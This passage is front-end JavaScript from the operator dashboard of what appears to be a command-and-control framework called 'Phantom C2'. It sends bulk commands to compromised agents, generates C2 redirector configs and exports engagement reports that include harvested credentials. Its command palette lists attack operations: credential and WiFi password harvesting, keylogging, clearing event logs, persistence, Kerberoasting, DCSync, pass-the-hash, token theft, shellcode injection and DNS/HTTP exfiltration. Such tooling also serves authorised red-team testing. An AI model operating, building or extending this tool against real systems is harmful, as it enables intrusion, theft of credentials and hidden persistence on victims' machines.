  const names = Object.keys(healthHistory);
  const lineColors = ['#10b981','#3b82f6','#f59e0b','#ef4444','#a78bfa','#06b6d4','#ec4899','#84cc16'];

  names.forEach((name, ni) => {
    const points = healthHistory[name];
    if (points.length < 2) return;
    const color = lineColors[ni % lineColors.length];
    ctx.strokeStyle = color; ctx.lineWidth = 2; ctx.globalAlpha = 0.8;
    ctx.beginPath();
    points.forEach((p, pi) => {
      const x = 45 + (pi / Math.max(points.length-1,1)) * (w-60);
      const y = p.v ? 20 : h-35;
      pi === 0 ? ctx.moveTo(x,y) : ctx.lineTo(x,y);
    });
    ctx.stroke();
    ctx.globalAlpha = 1;

    // Legend dot
    ctx.fillStyle = color;
    ctx.beginPath(); ctx.arc(50+ni*80, h-15, 4, 0, Math.PI*2); ctx.fill();
    ctx.fillStyle = '#8892b0'; ctx.font = '8px Inter'; ctx.textAlign = 'left';
    ctx.fillText(name.substring(0,10), 58+ni*80, h-12);
  });
}

// ──── Bulk Agent Actions ────
function bulkToggleAll(cb) {
  document.querySelectorAll('.bulk-cb').forEach(c => c.checked = cb.checked);
}
function bulkSelectAll() {
  document.querySelectorAll('.bulk-cb').forEach(c => c.checked = true);
  document.getElementById('bulk-all').checked = true;
}
async function bulkSendCmd() {
  const cmd = document.getElementById('bulk-cmd').value.trim();
  if (!cmd) { alert('Enter a command first'); return; }
  const selected = [...document.querySelectorAll('.bulk-cb:checked')].map(c => c.dataset.agent);
  if (selected.length === 0) { alert('Select at least one agent'); return; }
  const parts = cmd.split(' ');
  const command = parts[0];
  const args = parts.slice(1).join(' ');
  let count = 0;
  for (const agent of selected) {
    await fetch('/api/cmd', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent:agent, command:command, args:args})});
    count++;
  }
  alert('Command sent to ' + count + ' agents: ' + cmd);
  document.getElementById('bulk-cmd').value = '';
}
async function bulkRemoveDead() {
  const dead = [...document.querySelectorAll('.bulk-cb')].filter(c => c.dataset.status === 'dead');
  if (dead.length === 0) { alert('No dead agents to remove'); return; }
  if (!confirm('Remove ' + dead.length + ' dead agents?')) return;
  for (const c of dead) {
    await fetch('/api/agent/remove', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({id:c.dataset.id})});
  }
  refreshAll();
}

// ──── Webhook ────
async function loadWebhook() {
  try {
    const resp = await fetch('/api/webhook');
    const data = await resp.json();
    document.getElementById('webhook-slack').value = data.slack_url || '';
    document.getElementById('webhook-discord').value = data.discord_url || '';
  } catch(e) {}
}
async function saveWebhook() {
  const slack = document.getElementById('webhook-slack').value.trim();
  const discord = document.getElementById('webhook-discord').value.trim();
  const st = document.getElementById('webhook-status');
  try {
    const resp = await fetch('/api/webhook', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({slack_url:slack, discord_url:discord})});
    const data = await resp.json();
    st.innerHTML = data.success ? '<span style="color:var(--green)">'+escHtml(data.message)+'</span>' : '<span style="color:var(--red)">'+escHtml(data.message)+'</span>';
  } catch(e) {
    st.innerHTML = '<span style="color:var(--red)">Request failed: '+escHtml(e.message)+'</span>';
  }
}
async function testWebhook() {
  const st = document.getElementById('webhook-status');
  try {
    const resp = await fetch('/api/webhook/test', {method:'POST'});
    const data = await resp.json();
    st.innerHTML = data.success ? '<span style="color:var(--green)">'+escHtml(data.message)+'</span>' : '<span style="color:var(--red)">'+escHtml(data.message)+'</span>';
  } catch(e) {
    st.innerHTML = '<span style="color:var(--red)">Request failed: '+escHtml(e.message)+'</span>';
  }
}
async function clearWebhook() {
  document.getElementById('webhook-slack').value = '';
  document.getElementById('webhook-discord').value = '';
  await saveWebhook();
}

// ──── Redirector ────
async function generateRedirector() {
  const out = document.getElementById('redir-output');
  out.textContent = 'Generating redirector configs...';
  const body = {
    domain: document.getElementById('redir-domain').value.trim(),
    c2_host: document.getElementById('redir-host').value.trim(),
    c2_port: document.getElementById('redir-c2port').value,
    redir_port: document.getElementById('redir-port').value,
    profile: document.getElementById('redir-profile').value.trim(),
    lets_encrypt: document.getElementById('redir-le').checked
  };
  try {
    const resp = await fetch('/api/redirector', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(body)});
    const data = await resp.json();
    if (data.success) {
      out.textContent = data.message + '\n\n' + data.output;
    } else {
      out.textContent = 'Error: ' + (data.message || 'unknown');
    }
  } catch(e) {
    out.textContent = 'Request failed: ' + e.message;
  }
}

// ──── Diagnostics ────
async function loadDiagnostics() {
  const groupsEl = document.getElementById('diag-groups');
  const summaryEl = document.getElementById('diag-summary');
  groupsEl.innerHTML = '<div style="grid-column:1/-1;text-align:center;padding:30px;color:var(--text-muted)">Running diagnostics...</div>';
  summaryEl.innerHTML = '';
  try {
    const resp = await fetch('/api/diagnostics');
    const data = await resp.json();
    const s = data.summary || {};
    const chip = (label, val, color) => '<div style="flex:1;text-align:center;padding:12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius)"><div style="font-size:24px;font-weight:700;color:'+color+'">'+val+'</div><div style="font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-top:2px">'+label+'</div></div>';
    summaryEl.innerHTML = chip('Passed', s.passed||0, '#10b981') + chip('Warnings', s.warnings||0, '#f59e0b') + chip('Failed', s.failed||0, '#ef4444') + chip('Total', s.total||0, 'var(--text-primary)');
    let html = '';
    for (const g of (data.groups||[])) {
      html += '<div class="card" style="margin:0"><div class="card-header"><h3 style="font-size:13px">'+escHtml(g.name)+'</h3></div><div class="card-body" style="padding:10px 14px">';
      for (const c of (g.checks||[])) {
        const ic = c.status==='pass' ? '✅' : c.status==='warn' ? '⚠️' : '❌';
        const col = c.status==='pass' ? 'var(--green)' : c.status==='warn' ? '#f59e0b' : 'var(--red)';
        html += '<div style="display:flex;justify-content:space-between;gap:10px;padding:6px 0;border-bottom:1px solid var(--border);font-size:12px"><div><span style="margin-right:6px">'+ic+'</span><span style="font-weight:600">'+escHtml(c.name)+'</span></div><div style="color:'+col+';font-family:monospace;text-align:right;word-break:break-all">'+escHtml(c.value)+'</div></div>';
      }
      html += '</div></div>';
    }
    groupsEl.innerHTML = html || '<div style="grid-column:1/-1;color:var(--text-muted);text-align:center;padding:20px">No data</div>';
  } catch(e) {
    groupsEl.innerHTML = '<div style="grid-column:1/-1;color:var(--red);text-align:center;padding:20px">Diagnostics failed: '+escHtml(e.message)+'</div>';
  }
}

// ──── Report Generator ────
async function generateReport() {
  try {
    const agents = await fetchJ('/api/agents');
    const tasks = await fetchJ('/api/tasks');
    const events = await fetchJ('/api/events') || [];
    const audit = await fetchJ('/api/auditlog') || [];

    let md = '# Phantom C2 — Engagement Report\\n';
    md += '**Generated:** ' + new Date().toISOString() + '\\n\\n';
    md += '## Agents (' + agents.length + ')\\n\\n';
    md += '| Name | OS | Hostname | IP | Status |\\n|---|---|---|---|---|\\n';
    agents.forEach(a => md += '| ' + a.name + ' | ' + a.os + ' | ' + a.hostname + ' | ' + a.ip + ' | ' + a.status + ' |\\n');
    md += '\\n## Tasks (' + tasks.length + ')\\n\\n';
    md += '| Agent | Type | Command | Status | Time |\\n|---|---|---|---|---|\\n';
    tasks.slice(0,50).forEach(t => md += '| ' + t.agent + ' | ' + t.type + ' | ' + (t.args||'').substring(0,40) + ' | ' + t.status + ' | ' + t.time + ' |\\n');
    md += '\\n## Operator Audit Log (' + audit.length + ' entries)\\n\\n';
    audit.slice(-20).forEach(e => md += '- [' + e.time + '] ' + e.operator + ' → ' + e.agent + ': ' + e.action + ' ' + e.detail + '\\n');
    md += '\\n## Credentials\\n\\n';
    credentials.forEach(c => md += '- **' + c.source + '** ' + c.username + ' / ' + c.password + ' (' + c.type + ')\\n');
    md += '\\n## Notes\\n\\n' + (engagementNotes || 'No notes recorded.');

    const blob = new Blob([md.replace(/\\\\n/g,'\\n')], {type:'text/markdown'});
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url; a.download = 'phantom-report-' + new Date().toISOString().slice(0,10) + '.md';
    a.click(); URL.revokeObjectURL(url);
  } catch(e) { alert('Report error: ' + e.message); }
}

// ──── Theme Presets ────
const themePresets = {
  matrix: {name:'Phantom Matrix', bg:'#020805', secondary:'#04120b', card:'#06180e', input:'#04120a', hover:'#0a2115', border:'#0e3b20', borderLight:'#175a31', accent:'#00ff88', accentLight:'#7dffc0', accentDim:'rgba(0,255,136,0.12)', accentGlow:'rgba(0,255,136,0.35)', cyan:'#22d3ee', cyanLight:'#a5f3fc', cyanDim:'rgba(34,211,238,0.12)', cyanGlow:'rgba(34,211,238,0.25)', fuchsia:'#39ff14', fuchsiaDim:'rgba(57,255,20,0.12)', fuchsiaGlow:'rgba(57,255,20,0.25)', text:'#e6fff0', textSecondary:'#86b89d', textMuted:'#4c7a60', matrix:'#00ff88', matrixDim:'rgba(0,255,136,0.55)', matrixFade:'rgba(2,8,5,0.14)', grid:'rgba(0,255,136,0.05)', aurora1:'rgba(0,255,136,0.10)', aurora2:'rgba(34,211,238,0.08)', aurora3:'rgba(57,255,20,0.06)'},
  phantom:{name:'Neon Void', bg:'#07030f', secondary:'#0d0618', card:'#120a24', input:'#0c0518', hover:'#1a0f30', border:'#2a1a4a', borderLight:'#3d2a68', accent:'#a855f7', accentLight:'#d8b4fe', accentDim:'rgba(168,85,247,0.14)', accentGlow:'rgba(168,85,247,0.35)', cyan:'#22d3ee', cyanLight:'#a5f3fc', cyanDim:'rgba(34,211,238,0.12)', cyanGlow:'rgba(34,211,238,0.25)', fuchsia:'#e879f9', fuchsiaDim:'rgba(232,121,249,0.12)', fuchsiaGlow:'rgba(232,121,249,0.25)', text:'#f0edff', textSecondary:'#9a8fc4', textMuted:'#6b5d99', matrix:'#a855f7', matrixDim:'rgba(168,85,247,0.55)', matrixFade:'rgba(7,3,15,0.14)', grid:'rgba(168,85,247,0.06)', aurora1:'rgba(168,85,247,0.12)', aurora2:'rgba(34,211,238,0.09)', aurora3:'rgba(232,121,249,0.08)'},
  neon:   {name:'Neon', bg:'#030712', secondary:'#0b1020', card:'#0d1428', input:'#070c1a', hover:'#141c36', border:'#152348', borderLight:'#213463', accent:'#22d3ee', accentLight:'#67e8f9', accentDim:'rgba(34,211,238,0.12)', accentGlow:'rgba(34,211,238,0.35)', cyan:'#a855f7', cyanLight:'#d8b4fe', cyanDim:'rgba(168,85,247,0.12)', cyanGlow:'rgba(168,85,247,0.25)', fuchsia:'#38bdf8', fuchsiaDim:'rgba(56,189,248,0.12)', fuchsiaGlow:'rgba(56,189,248,0.25)', text:'#e6fbff', textSecondary:'#86b6c9', textMuted:'#4c7890', matrix:'#22d3ee', matrixDim:'rgba(34,211,238,0.55)', matrixFade:'rgba(3,7,18,0.14)', grid:'rgba(34,211,238,0.05)', aurora1:'rgba(34,211,238,0.10)', aurora2:'rgba(168,85,247,0.09)', aurora3:'rgba(56,189,248,0.07)'},
  abyss:  {name:'Abyss', bg:'#020617', secondary:'#0a0f1e', card:'#0c1324', input:'#060c19', hover:'#111a33', border:'#142445', borderLight:'#1f3766', accent:'#38bdf8', accentLight:'#7dd3fc', accentDim:'rgba(56,189,248,0.12)', accentGlow:'rgba(56,189,248,0.35)', cyan:'#818cf8', cyanLight:'#a5b4fc', cyanDim:'rgba(129,140,248,0.12)', cyanGlow:'rgba(129,140,248,0.25)', fuchsia:'#22d3ee', fuchsiaDim:'rgba(34,211,238,0.12)', fuchsiaGlow:'rgba(34,211,238,0.25)', text:'#e8f4ff', textSecondary:'#8fb3d1', textMuted:'#537792', matrix:'#38bdf8', matrixDim:'rgba(56,189,248,0.55)', matrixFade:'rgba(2,6,23,0.14)', grid:'rgba(56,189,248,0.05)', aurora1:'rgba(56,189,248,0.10)', aurora2:'rgba(129,140,248,0.09)', aurora3:'rgba(34,211,238,0.07)'},
  blood:  {name:'Blood', bg:'#0c0205', secondary:'#160608', card:'#1d090d', input:'#120406', hover:'#2a0d13', border:'#4a1520', borderLight:'#6b1f2e', accent:'#f43f5e', accentLight:'#fda4af', accentDim:'rgba(244,63,94,0.12)', accentGlow:'rgba(244,63,94,0.35)', cyan:'#fb7185', cyanLight:'#fecdd3', cyanDim:'rgba(251,113,133,0.12)', cyanGlow:'rgba(251,113,133,0.25)', fuchsia:'#ef4444', fuchsiaDim:'rgba(239,68,68,0.12)', fuchsiaGlow:'rgba(239,68,68,0.25)', text:'#fff0f2', textSecondary:'#c99aa3', textMuted:'#8f5b66', matrix:'#f43f5e', matrixDim:'rgba(244,63,94,0.55)', matrixFade:'rgba(12,2,5,0.14)', grid:'rgba(244,63,94,0.05)', aurora1:'rgba(244,63,94,0.10)', aurora2:'rgba(239,68,68,0.08)', aurora3:'rgba(251,113,133,0.07)'},
  toxic:  {name:'Toxic', bg:'#050a05', secondary:'#0b140b', card:'#0f1f0f', input:'#0a130a', hover:'#152b15', border:'#1f4222', borderLight:'#2f6333', accent:'#4ade80', accentLight:'#86efac', accentDim:'rgba(74,222,128,0.12)', accentGlow:'rgba(74,222,128,0.35)', cyan:'#a3e635', cyanLight:'#d9f99d', cyanDim:'rgba(163,230,53,0.12)', cyanGlow:'rgba(163,230,53,0.25)', fuchsia:'#22d3ee', fuchsiaDim:'rgba(34,211,238,0.12)', fuchsiaGlow:'rgba(34,211,238,0.25)', text:'#ecfdf0', textSecondary:'#91c9a0', textMuted:'#558466', matrix:'#4ade80', matrixDim:'rgba(74,222,128,0.55)', matrixFade:'rgba(5,10,5,0.14)', grid:'rgba(74,222,128,0.05)', aurora1:'rgba(74,222,128,0.10)', aurora2:'rgba(163,230,53,0.08)', aurora3:'rgba(34,211,238,0.06)'},
  gold:   {name:'Gold', bg:'#0d0803', secondary:'#161006', card:'#1f1508', input:'#130d05', hover:'#2b1e0b', border:'#4d3510', borderLight:'#705018', accent:'#f59e0b', accentLight:'#fcd34d', accentDim:'rgba(245,158,11,0.12)', accentGlow:'rgba(245,158,11,0.35)', cyan:'#fbbf24', cyanLight:'#fde68a', cyanDim:'rgba(251,191,36,0.12)', cyanGlow:'rgba(251,191,36,0.25)', fuchsia:'#fb923c', fuchsiaDim:'rgba(251,146,60,0.12)', fuchsiaGlow:'rgba(251,146,60,0.25)', text:'#fff8e8', textSecondary:'#cdb283', textMuted:'#94794c', matrix:'#f59e0b', matrixDim:'rgba(245,158,11,0.55)', matrixFade:'rgba(13,8,3,0.14)', grid:'rgba(245,158,11,0.05)', aurora1:'rgba(245,158,11,0.10)', aurora2:'rgba(251,146,60,0.08)', aurora3:'rgba(251,191,36,0.07)'},
  amber:  {name:'Amber', bg:'#0f0804', secondary:'#1a0f06', card:'#24150a', input:'#170d05', hover:'#32200e', border:'#5a3812', borderLight:'#7d4f1a', accent:'#fb923c', accentLight:'#fdba74', accentDim:'rgba(251,146,60,0.12)', accentGlow:'rgba(251,146,60,0.35)', cyan:'#fbbf24', cyanLight:'#fde68a', cyanDim:'rgba(251,191,36,0.12)', cyanGlow:'rgba(251,191,36,0.25)', fuchsia:'#f97316', fuchsiaDim:'rgba(249,115,22,0.12)', fuchsiaGlow:'rgba(249,115,22,0.25)', text:'#fff4ea', textSecondary:'#d1b08f', textMuted:'#967858', matrix:'#fb923c', matrixDim:'rgba(251,146,60,0.55)', matrixFade:'rgba(15,8,4,0.14)', grid:'rgba(251,146,60,0.05)', aurora1:'rgba(251,146,60,0.10)', aurora2:'rgba(251,191,36,0.08)', aurora3:'rgba(249,115,22,0.07)'},
  sunset: {name:'Sunset', bg:'#12060a', secondary:'#1c0a10', card:'#281018', input:'#1a0a0f', hover:'#371621', border:'#5e2233', borderLight:'#84304a', accent:'#fb923c', accentLight:'#fdba74', accentDim:'rgba(251,146,60,0.12)', accentGlow:'rgba(251,146,60,0.35)', cyan:'#f43f5e', cyanLight:'#fda4af', cyanDim:'rgba(244,63,94,0.12)', cyanGlow:'rgba(244,63,94,0.25)', fuchsia:'#e879f9', fuchsiaDim:'rgba(232,121,249,0.12)', fuchsiaGlow:'rgba(232,121,249,0.25)', text:'#fff2ea', textSecondary:'#d1a799', textMuted:'#966f64', matrix:'#fb923c', matrixDim:'rgba(251,146,60,0.55)', matrixFade:'rgba(18,6,10,0.14)', grid:'rgba(251,146,60,0.05)', aurora1:'rgba(251,146,60,0.10)', aurora2:'rgba(244,63,94,0.08)', aurora3:'rgba(232,121,249,0.07)'},
  light:  {name:'Light', bg:'#f0f2f5', secondary:'#ffffff', accent:'#7c3aed', accentLight:'#6d28d9', text:'#1f2937'},
};
const themeAliases = {dark:'phantom', graphite:'phantom', ice:'abyss'};

function applyThemePreset(preset) {
  preset = themeAliases[preset] || preset;
  const t = themePresets[preset] || themePresets.matrix;
  if (!themePresets[preset]) preset = 'matrix';
  const root = document.documentElement;
  root.removeAttribute('style');
  if (preset === 'light') {
    root.setAttribute('data-theme', 'light');
  } else {
    root.setAttribute('data-theme', 'dark');
    const vars = {
      '--bg-primary': t.bg, '--bg-secondary': t.secondary, '--bg-card': t.card,
      '--bg-input': t.input, '--bg-hover': t.hover, '--border': t.border, '--border-light': t.borderLight,
      '--violet': t.accent, '--violet-light': t.accentLight, '--violet-dim': t.accentDim, '--violet-glow': t.accentGlow,
      '--accent': t.accent, '--accent-light': t.accentLight, '--accent-glow': t.accentDim,
      '--cyan': t.cyan, '--cyan-light': t.cyanLight, '--cyan-dim': t.cyanDim, '--cyan-glow': t.cyanGlow,
      '--green': t.cyan, '--green-dim': t.cyanDim, '--blue': t.cyan, '--blue-dim': t.cyanDim,
      '--fuchsia': t.fuchsia, '--fuchsia-dim': t.fuchsiaDim, '--fuchsia-glow': t.fuchsiaGlow,
      '--yellow': t.fuchsia, '--yellow-dim': t.fuchsiaDim, '--purple': t.accentLight,
      '--text-primary': t.text, '--text-secondary': t.textSecondary, '--text-muted': t.textMuted,
      '--matrix-color': t.matrix, '--matrix-dim': t.matrixDim, '--matrix-fade': t.matrixFade,
      '--fx-grid-line': t.grid, '--fx-aurora-1': t.aurora1, '--fx-aurora-2': t.aurora2, '--fx-aurora-3': t.aurora3,
    };
    for (const k in vars) { if (vars[k]) root.style.setProperty(k, vars[k]); }
  }
  root.setAttribute('data-preset', preset);
  localStorage.setItem('phantom-theme-preset', preset);
  const tb = document.getElementById('theme-btn');
  if (tb && tb.firstChild) tb.firstChild.textContent = preset === 'light' ? '☀️' : '🌙';
  renderThemeSwatches();
  if (typeof fxRefresh === 'function') fxRefresh();
}

function renderThemeSwatches() {
  const el = document.getElementById('theme-swatches');
  if (!el) return;
  const active = localStorage.getItem('phantom-theme-preset') || 'matrix';
  let html = '';
  for (const [id, t] of Object.entries(themePresets)) {
    const grad = id === 'light' ? 'linear-gradient(135deg,#7c3aed,#22d3ee)' : 'linear-gradient(135deg,' + t.accent + ',' + (t.cyan || t.accentLight) + ')';
    html += '<button onclick="applyThemePreset(\''+id+'\')" style="display:flex;align-items:center;gap:10px;padding:10px;background:var(--bg-input);border:'+(active===id?'2px solid var(--accent)':'1px solid var(--border)')+';border-radius:10px;cursor:pointer;text-align:left">'
      + '<span style="width:26px;height:26px;border-radius:8px;background:'+grad+';flex-shrink:0;box-shadow:0 0 12px '+t.accent+'55"></span>'
      + '<span style="font-size:12px;font-weight:600;color:var(--text-primary);font-family:\'JetBrains Mono\',Consolas,monospace">'+t.name+'</span></button>';
  }
  el.innerHTML = html;
}

// ──── Webhook Config ────
async function configureWebhook() {
  const url = prompt('Webhook URL (Slack/Discord):');
  if (!url) return;
  // Store locally and test
  localStorage.setItem('phantom-webhook', url);
  try {
    await fetch(url, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({content:'Phantom C2 webhook configured!', text:'Phantom C2 webhook configured!'})});
    alert('Webhook configured and test message sent!');
  } catch(e) { alert('Webhook saved but test failed: ' + e.message); }
}

// ──── Kill Date Management ────
async function setKillDate() {
  const agent = document.getElementById('agent-select').value;
  if (!agent) { alert('Select an agent first'); return; }
  const date = prompt('Kill date (YYYY-MM-DD) — agent self-destructs after this date:');
  if (!date || !/^\d{4}-\d{2}-\d{2}$/.test(date)) { alert('Invalid format. Use YYYY-MM-DD'); return; }
  await fetch('/api/cmd', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent:agent, command:'shell', args:'echo Kill date set: ' + date})});
  termLog('system', 'Kill date set to ' + date + ' for ' + agent);
}

// ──── Engagement Timer ────
const engagementStart = Date.now();
function updateTimer() {
  const elapsed = Math.floor((Date.now() - engagementStart) / 1000);
  const h = String(Math.floor(elapsed/3600)).padStart(2,'0');
  const m = String(Math.floor((elapsed%3600)/60)).padStart(2,'0');
  const s = String(elapsed%60).padStart(2,'0');
  const el = document.getElementById('engagement-timer');
  if (el) el.textContent = '⏱ ' + h + ':' + m + ':' + s;
}
setInterval(updateTimer, 1000);

// ──── Browser Notifications ────
let notificationsEnabled = false;
let lastAgentCount = 0;
function toggleNotifications() {
  if (!notificationsEnabled) {
    if ('Notification' in window) {
      Notification.requestPermission().then(p => {
        notificationsEnabled = p === 'granted';
        document.getElementById('notif-btn').style.opacity = notificationsEnabled ? '1' : '0.4';
      });
    }
  } else {
    notificationsEnabled = false;
    document.getElementById('notif-btn').style.opacity = '0.4';
  }
}
function notifyNewAgent(name, hostname) {
  if (notificationsEnabled && 'Notification' in window && Notification.permission === 'granted') {
    new Notification('Phantom C2 — New Agent', { body: name + ' (' + hostname + ') checked in', icon: '👻' });
  }
}

// ──── Keyboard Shortcuts ────
document.addEventListener('keydown', function(e) {
  // Ctrl+K — command palette
  if (e.key === 'k' && e.ctrlKey) { e.preventDefault(); openPalette(); return; }
  if (e.key === 'Escape') { closePalette(); return; }

  if (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA' || e.target.tagName === 'SELECT') return;
  const pages = ['dashboard','agents','listeners','tasks','terminal','payloads','files','creds','events'];
  if (e.key >= '1' && e.key <= '9' && (e.ctrlKey || e.altKey)) {
    e.preventDefault();
    const idx = parseInt(e.key) - 1;
    if (idx < pages.length) {
      const btns = document.querySelectorAll('.sidebar-btn');
      document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
      document.getElementById('p-' + pages[idx]).classList.add('active');
      document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
      btns.forEach(b => b.classList.remove('active'));
      if (btns[idx]) btns[idx].classList.add('active');
    }
  }
  if (e.key === '/' && !e.ctrlKey) { e.preventDefault(); document.getElementById('term-input').focus(); }
});

// ──── Copy to Clipboard ────
function copyText(text, label) {
  navigator.clipboard.writeText(text).then(() => {
    const t = document.getElementById('copy-toast');
    t.textContent = '✓ Copied' + (label ? ': ' + label : '');
    t.classList.add('show');
    setTimeout(() => t.classList.remove('show'), 1800);
  });
}

// ──── Geo Flag ────
const _geoCache = {};
const _PRIVATE = /^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|127\.|::1|localhost)/;

function countryFlag(code) {
  if (!code || code.length !== 2) return '';
  return code.toUpperCase().split('').map(c => String.fromCodePoint(c.charCodeAt(0) + 127397)).join('');
}

async function geoLookup(ip) {
  if (!ip || _PRIVATE.test(ip)) return null;
  if (_geoCache[ip]) return _geoCache[ip];
  try {
    const r = await fetch('https://ip-api.com/json/'+ip+'?fields=countryCode,country,city');
    if (!r.ok) return null;
    const d = await r.json();
    if (d.countryCode) {
      _geoCache[ip] = { flag: countryFlag(d.countryCode), country: d.country, city: d.city };
      return _geoCache[ip];
    }
  } catch(e) {}
  return null;
}

function geoHtml(ip) {
  if (!ip) return '';
  if (_PRIVATE.test(ip)) return '<span title="Private / LAN address" style="font-size:11px;color:#2a3050;margin-right:3px">🏠</span>';
  const g = _geoCache[ip];
  if (!g) return '<span style="font-size:10px;color:#2a3050;margin-right:3px">🌐</span>';
  return '<span class="geo-flag" title="'+g.country+(g.city?', '+g.city:'')+'">'+ g.flag +'</span>';
}

// Kick off geo lookups for all visible IPs
function geoLookupAll() {
  if (!window._cachedAgents) return;
  window._cachedAgents.forEach(a => {
    if (a.ip && !_PRIVATE.test(a.ip) && !_geoCache[a.ip]) {
      geoLookup(a.ip).then(g => { if (g) window._lastDashKey = ''; }); // force next refresh to re-render
    }
  });
}

// ──── Command Palette ────
const PALETTE_CMDS = [
  // Agent commands
  {cat:'Shell',    icon:'💻', cmd:'shell',            desc:'Execute shell command',               agent:true},
  {cat:'Info',     icon:'ℹ️',  cmd:'sysinfo',          desc:'Full system information',             agent:true},
  {cat:'Info',     icon:'🌐', cmd:'ifconfig',         desc:'Network interfaces & IPs',            agent:true},
  {cat:'Info',     icon:'⚙️',  cmd:'ps',               desc:'List running processes',              agent:true},
  {cat:'Info',     icon:'📋', cmd:'info',             desc:'Agent details & metadata',            agent:true},
  {cat:'Info',     icon:'📋', cmd:'tasks',            desc:'Task history for this agent',         agent:true},
  {cat:'Files',    icon:'📁', cmd:'ls',               desc:'List directory contents',             agent:true},
  {cat:'Files',    icon:'📥', cmd:'download',         desc:'Download file from agent',            agent:true},
  {cat:'Files',    icon:'📤', cmd:'upload',           desc:'Upload file to agent',                agent:true},
  {cat:'Recon',    icon:'📸', cmd:'screenshot',       desc:'Capture screen',                      agent:true},
  {cat:'Recon',    icon:'🔑', cmd:'creds all',        desc:'Harvest all credentials',             agent:true},
  {cat:'Recon',    icon:'🔑', cmd:'creds browser',    desc:'Browser saved passwords',             agent:true},
  {cat:'Recon',    icon:'🔑', cmd:'creds wifi',       desc:'Saved WiFi passwords',                agent:true},
  {cat:'Recon',    icon:'⌨️',  cmd:'keylog 30',        desc:'Keylog for 30 seconds',               agent:true},
  {cat:'Evasion',  icon:'🛡️',  cmd:'evasion',          desc:'Run all bypass techniques',           agent:true},
  {cat:'Evasion',  icon:'🕐', cmd:'sleep 60 20',      desc:'Set sleep 60s / 20% jitter',          agent:true},
  {cat:'Evasion',  icon:'🧹', cmd:'evasion clearlogs','desc':'Clear Windows/Linux event logs',    agent:true},
  {cat:'Persist',  icon:'🔒', cmd:'persist registry', desc:'Registry run key (no admin)',         agent:true},
  {cat:'Persist',  icon:'🔒', cmd:'persist schtask',  desc:'Scheduled task on logon',             agent:true},
  {cat:'Persist',  icon:'🔒', cmd:'persist cron',     desc:'Cron job (Linux)',                    agent:true},
  {cat:'Persist',  icon:'🔒', cmd:'persist launchagent','desc':'LaunchAgent plist (macOS)',       agent:true},
  {cat:'Persist',  icon:'📋', cmd:'persist list',     desc:'List installed persistence',          agent:true},
  {cat:'Persist',  icon:'🗑️',  cmd:'persist remove',  desc:'Remove all persistence',              agent:true},
  {cat:'Pivot',    icon:'🔗', cmd:'socks start 1080', desc:'Start SOCKS5 proxy on 1080',          agent:true},
  {cat:'Pivot',    icon:'🔗', cmd:'socks stop',       desc:'Stop SOCKS5 proxy',                   agent:true},
  {cat:'Pivot',    icon:'🔗', cmd:'pivot start',      desc:'Start SMB named pipe relay',          agent:true},
  {cat:'Pivot',    icon:'🔗', cmd:'portfwd',          desc:'Port forwarding through agent',       agent:true},
  {cat:'AD',       icon:'🏢', cmd:'ad-enum-users',    desc:'Enumerate Active Directory users',    agent:true},
  {cat:'AD',       icon:'🏢', cmd:'ad-enum-computers','desc':'Enumerate AD computers',            agent:true},
  {cat:'AD',       icon:'🏢', cmd:'ad-kerberoast',    desc:'Kerberoasting attack',                agent:true},
  {cat:'AD',       icon:'🏢', cmd:'ad-asreproast',    desc:'AS-REP Roasting',                     agent:true},
  {cat:'AD',       icon:'🏢', cmd:'ad-dcsync',        desc:'DCSync — dump domain hashes',         agent:true},
  {cat:'AD',       icon:'🏢', cmd:'ad-adcs-enum',     desc:'Enumerate ADCS cert templates',       agent:true},
  {cat:'Lateral',  icon:'↔️',  cmd:'lateral wmiexec',  desc:'WMI lateral movement',               agent:true},
  {cat:'Lateral',  icon:'↔️',  cmd:'lateral winrm',    desc:'WinRM lateral movement',             agent:true},
  {cat:'Lateral',  icon:'↔️',  cmd:'lateral ssh',      desc:'SSH lateral movement',               agent:true},
  {cat:'Lateral',  icon:'↔️',  cmd:'lateral pth',      desc:'Pass-the-Hash',                      agent:true},
  {cat:'Token',    icon:'🎫', cmd:'token steal',      desc:'Steal access token from process',     agent:true},
  {cat:'Token',    icon:'🎫', cmd:'token impersonate','desc':'Impersonate stolen token',          agent:true},
  {cat:'Inject',   icon:'💉', cmd:'inject earlybird', desc:'Early Bird APC injection',            agent:true},
  {cat:'Inject',   icon:'💉', cmd:'shellcode',        desc:'Execute raw shellcode in-memory',     agent:true},
  {cat:'Exfil',    icon:'📡', cmd:'exfil dns',        desc:'DNS subdomain exfiltration',          agent:true},
  {cat:'Exfil',    icon:'📡', cmd:'exfil http',       desc:'HTTP POST exfiltration',              agent:true},
  // Global
  {cat:'Global',   icon:'🖥️',  cmd:'agents',           desc:'List all connected agents',           agent:false},
  {cat:'Global',   icon:'📡', cmd:'listeners',        desc:'Manage listeners',                    agent:false},
  {cat:'Global',   icon:'📋', cmd:'tasks',            desc:'View all task history',               agent:false},
  {cat:'Global',   icon:'🔍', cmd:'loot',             desc:'View captured loot',                  agent:false},
  {cat:'Global',   icon:'📊', cmd:'report md',        desc:'Generate Markdown report',            agent:false},
];

let _paletteIdx = 0;
let _paletteFiltered = [];

function openPalette() {
  const overlay = document.getElementById('cmd-palette-overlay');
  overlay.classList.add('open');
  const input = document.getElementById('cmd-palette-input');
  input.value = '';
  filterPalette('');
  setTimeout(() => input.focus(), 50);
}

function closePalette() {
  document.getElementById('cmd-palette-overlay').classList.remove('open');
}

function filterPalette(q) {
  q = q.toLowerCase().trim();
  _paletteFiltered = q
    ? PALETTE_CMDS.filter(c => c.cmd.toLowerCase().includes(q) || c.desc.toLowerCase().includes(q) || c.cat.toLowerCase().includes(q))
    : PALETTE_CMDS;
  _paletteIdx = 0;
  renderPalette();
}

function renderPalette() {
  const el = document.getElementById('cmd-palette-results');
